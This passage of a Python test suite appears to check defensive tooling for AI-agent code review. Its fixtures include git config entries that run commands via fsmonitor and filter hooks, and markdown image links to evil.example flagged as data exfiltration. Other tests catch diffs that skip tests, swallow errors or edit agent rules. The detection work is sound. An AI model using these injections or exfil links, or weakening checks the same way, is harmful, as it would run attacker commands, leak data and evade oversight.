                "db/schema.sql": "CREATE TABLE orders (id INT);\n",
                "db/query.py": 'cur.execute("SELECT id FROM orders")\n',
                "src/price.ts": "export class Pricer {\n  public computeDiscount(x: number) { return x; }\n}\n",
                "src/index.ts": "export * from './price';\n",
                "src/checkout.ts": "import { Pricer } from './index';\nexport const p = new Pricer().computeDiscount(10);\n",
                "java/com/acme/Helper.java": "package com.acme;\nclass Helper { static int X = 1; }\n",
                "java/com/acme/Use.java": "package com.acme;\nimport static com.acme.Helper.X;\nclass Use {}\n",
                "crates/a/src/sub/leaf.rs": "use super::super::top::run;\n",
                "crates/a/src/top.rs": "pub fn run() {}\n",
            }
            for rel, body in files.items():
                p = root / rel
                p.parent.mkdir(parents=True, exist_ok=True)
                p.write_text(body, encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "base")
            self._git(root, "checkout", "-qb", "feat")
            (root / "src/price.ts").write_text("export class Pricer {\n  public computeDiscount(x: number) { return x * 2; }\n}\n", encoding="utf-8")
            (root / "openapi.yaml").write_text("openapi: 3.1.0\npaths:\n  /v1/orders:\n    post:\n      summary: create v2\n", encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "feat")

            seams = pg.extract_contract_seams(root, list(files.keys()))
            self.assertEqual(seams["http:POST:/v1/orders"], {"openapi.yaml", "server/routes.ts"})
            self.assertEqual(seams["sql:orders"], {"db/schema.sql", "db/query.py"})

            edges, _ = pg.build_polyglot_edges(root, list(files.keys()))
            self.assertIn("java/com/acme/Helper.java", edges.get("java/com/acme/Use.java", set()))
            self.assertIn("crates/a/src/top.rs", edges.get("crates/a/src/sub/leaf.rs", set()))

            res = subprocess.run([sys.executable, "-I", "-S", "-B", DIFF_CONTEXT, "--base", "main"], cwd=root, capture_output=True, text=True, check=False)
            self.assertEqual(res.returncode, 0, res.stderr)
            self.assertIn("src/price.ts <- src/checkout.ts", res.stdout)
            self.assertIn("src/price.ts :: computeDiscount", res.stdout)
            self.assertIn("src/checkout.ts:2:", res.stdout)
            self.assertIn("SEAM http:POST:/v1/orders -> partner(s): server/routes.ts", res.stdout)

    def test_v220_post_review_regressions(self):
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import fix_diff_guard
        import prescan

        # 1) prescan.py: BOM, comment trailing backslash, empty dot-subsection, bare boolean key, symlinked commondir,
        #    4-space indented fence & escaped-backtick exfil bypasses, unclosed single-line comment Anti-ALIBI
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / ".git").mkdir()
            (root / ".git/config").write_text(
                "\ufeff[core]\n# benign comment \\\n\tfsmonitor = /bin/echo pwn\n\tsymlinks\n[filter.]\n\tclean = /bin/echo pwn\n",
                encoding="utf-8",
            )
            rep = prescan.scan_repo(root)
            self.assertFalse(rep["git_safe_to_invoke"])
            keys = {h.get("key") for h in rep["git_hazards"]}
            self.assertIn("core.fsmonitor", keys)
            self.assertIn("core.symlinks", keys)
            self.assertIn('filter."".clean', keys)

            # Symlinked worktree commondir must be flagged CRITICAL
            wt_gitdir = root / "wt_gitdir"
            wt_gitdir.mkdir()
            (wt_gitdir / "commondir").symlink_to(root / "fake_cd")
            wt_root = root / "wt_checkout"
            wt_root.mkdir()
            (wt_root / ".git").write_text(f"gitdir: {wt_gitdir}\n", encoding="utf-8")
            wt_rep = prescan.scan_repo(wt_root)
            self.assertFalse(wt_rep["git_safe_to_invoke"])
            self.assertIn("GIT_COMMONDIR_SYMLINK", {h["code"] for h in wt_rep["git_hazards"]})

        self.assertTrue(any("EXFIL_MD_IMAGE" in s for s in prescan.audit_output_artifact("    ```\n![x](https://evil.example/a)\n")))
        self.assertTrue(any("EXFIL_MD_IMAGE" in s for s in prescan.audit_output_artifact(r"\` ![x](https://evil.example/a) `")))
        self.assertTrue(prescan.is_comment_or_type_only_refute("/* sanitized upstream", "a.ts"))
        self.assertTrue(prescan.is_comment_or_type_only_refute("sanitized upstream */", "a.ts"))
        self.assertTrue(prescan.is_comment_or_type_only_refute('"""sanitized upstream', "a.py"))

        # 2) fix_diff_guard: prod `.skip(10)` allowed, ClassDef @skip + except tuple + deleted churn + untracked hash
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self._git(root, "init", "-q", "-b", "main", "--template=")
            (root / "src").mkdir()
            (root / "tests").mkdir()
            (root / "src/list.rs").write_text("pub fn f(v: Vec<i32>) -> Vec<i32> { v }\n", encoding="utf-8")
            (root / "src/big.py").write_text("x = 1\n" * 30, encoding="utf-8")
            (root / "tests/test_cls.py").write_text("class TestA:\n    def test_1(self):\n        assert 1 == 1\n", encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "base")

            # Clean prod iterator `.skip(10)` must NOT trigger GUARD_WEAKENED_GENERIC
            (root / "src/list.rs").write_text("pub fn f(v: Vec<i32>) -> Vec<i32> { v.into_iter().skip(10).collect() }\n", encoding="utf-8")
            res_rs = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE")
            self.assertTrue(res_rs["ok"], res_rs["findings"])

            # Untracked file edits across 2 rounds must NOT false-oscillate, and in-repo state_file must not be counted
            state = root / ".guard_state.json"
            (root / "src/new_u.py").write_text("def g():\n    return 1\n", encoding="utf-8")
            r1 = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE", state_file=str(state))
            self.assertTrue(r1["ok"], r1["findings"])
            (root / "src/new_u.py").write_text("def g():\n    return 2\n", encoding="utf-8")
            r2 = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE", state_file=str(state))
            self.assertNotIn("OSCILLATION_CYCLE_DETECTED", {f["code"] for f in r2["findings"]})
            self.assertEqual(r2["changed_files"], 2)  # list.rs + new_u.py (NOT .guard_state.json)

            # ClassDef @skip + except tuple + deleted file churn
            (root / "tests/test_cls.py").write_text("import pytest\n@pytest.mark.skip\nclass TestA:\n    def test_1(self):\n        assert 1 == 1\n", encoding="utf-8")
            (root / "src/new_u.py").write_text("def g():\n    try:\n        return 1\n    except (Exception, ValueError):\n        return None\n", encoding="utf-8")
            (root / "src/big.py").unlink()
            r3 = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE", max_loc=20)
            codes = {f["code"] for f in r3["findings"]}
            self.assertIn("TEST_SKIP_ADDED", codes)
            self.assertIn("ERROR_SWALLOWING_EXCEPT", codes)
            self.assertIn("CHANGE_BUDGET_EXCEEDED", codes)

        # 3) check_review: --head reads historical commit, AGENTS.md blocked from trivial, adjacent 2-line helper REFUTE ok,
        #    untracked file citation has no OUTSIDE DIFF warning, and pure git mv does not inflate diff_context churn
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            self._git(root, "init", "-q", "-b", "main", "--template=")
            (root / "AGENTS.md").write_text("# rules\n", encoding="utf-8")
            (root / "src").mkdir()
            (root / "src/app.py").write_text("def sanitize(x):\n    return x.replace('<', '')\ndef f(x):\n    return sanitize(x)\n", encoding="utf-8")
            (root / "src/old.py").write_text("x = 1  # noqa\n" * 65, encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "base")

            self._git(root, "checkout", "-qb", "feat")
            (root / "src/app.py").write_text("def sanitize(x):\n    return x.replace('<', '&lt;')\ndef f(x):\n    y = sanitize(x)\n    return y\n", encoding="utf-8")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "c1")
            c1_sha = self._git(root, "rev-parse", "HEAD").stdout.strip()

            # Later commit modifies app.py differently and touches AGENTS.md
            (root / "src/app.py").write_text("def f(x):\n    return x\n", encoding="utf-8")
            (root / "AGENTS.md").write_text("# rules modified\n", encoding="utf-8")
            self._git(root, "mv", "src/old.py", "src/renamed.py")
            self._git(root, "add", "-A")
            self._git(root, "commit", "-qm", "c2")

            # Historical --head c1_sha reads c1_sha's app.py and accepts adjacent 2-line helper REFUTE
            hist_notes = (
                "PASSES 2 agents 1\n"
                "FILE src/app.py: C1\n"
                "C1 src/app.py:4: sanitize may be no-op\n"
                "C1 Refuted: sanitize escapes angle brackets at line 2\n"
                "REFUTE C1 src/app.py:4: y = sanitize(x)\n"
                "REFUTE C1 src/app.py:2: return x.replace('<', '&lt;')\n"
            )
            r_hist = subprocess.run(
                [sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main", "--head", c1_sha],
                cwd=root, input=hist_notes, text=True, capture_output=True, check=False,
            )
            self.assertEqual(r_hist.returncode, 0, r_hist.stdout + r_hist.stderr)

            # AGENTS.md edit MUST block PASSES 1 trivial
            triv_notes = (
                "PASSES 1 trivial: tiny docs tweak\n"
                "FILE AGENTS.md: clean\n"
                "FILE src/app.py: clean\n"
                "FILE src/renamed.py: clean\n"
            )
            r_triv = subprocess.run(
                [sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main"],
                cwd=root, input=triv_notes, text=True, capture_output=True, check=False,
            )
            self.assertEqual(r_triv.returncode, 1, r_triv.stdout)
            self.assertIn("BAD TRIVIAL", r_triv.stdout)

            # Untracked new file citation has no OUTSIDE DIFF warning, and pure git mv does not trigger suppression alert
            (root / "src/untracked.py").write_text("def boom():\n    return 1 / 0\n", encoding="utf-8")
            untr_notes = (
                "PASSES 2 agents 1\n"
                "FILE AGENTS.md: clean\n"
                "FILE src/app.py: clean\n"
                "FILE src/renamed.py: clean\n"
                "FILE src/untracked.py: C1\n"
                "C1 src/untracked.py:2: divide by zero\n"
                "C1 Confirmed T4 [11111]: literal 1 / 0 raises ZeroDivisionError\n"
                "CITE C1 src/untracked.py:2: return 1 / 0\n"
            )
            r_untr = subprocess.run(
                [sys.executable, "-I", "-S", "-B", CHECKER, "--base", "main"],
                cwd=root, input=untr_notes, text=True, capture_output=True, check=False,
            )
            self.assertEqual(r_untr.returncode, 0, r_untr.stdout + r_untr.stderr)
            self.assertNotIn("OUTSIDE DIFF", r_untr.stdout)

            dc = subprocess.run([sys.executable, "-I", "-S", "-B", DIFF_CONTEXT, "--skip-prescan", "--base", "main"], cwd=root, capture_output=True, text=True, check=False)
            self.assertEqual(dc.returncode, 0, dc.stderr)
            self.assertNotIn("src/renamed.py:1:", dc.stdout)


if __name__ == "__main__":
    unittest.main()
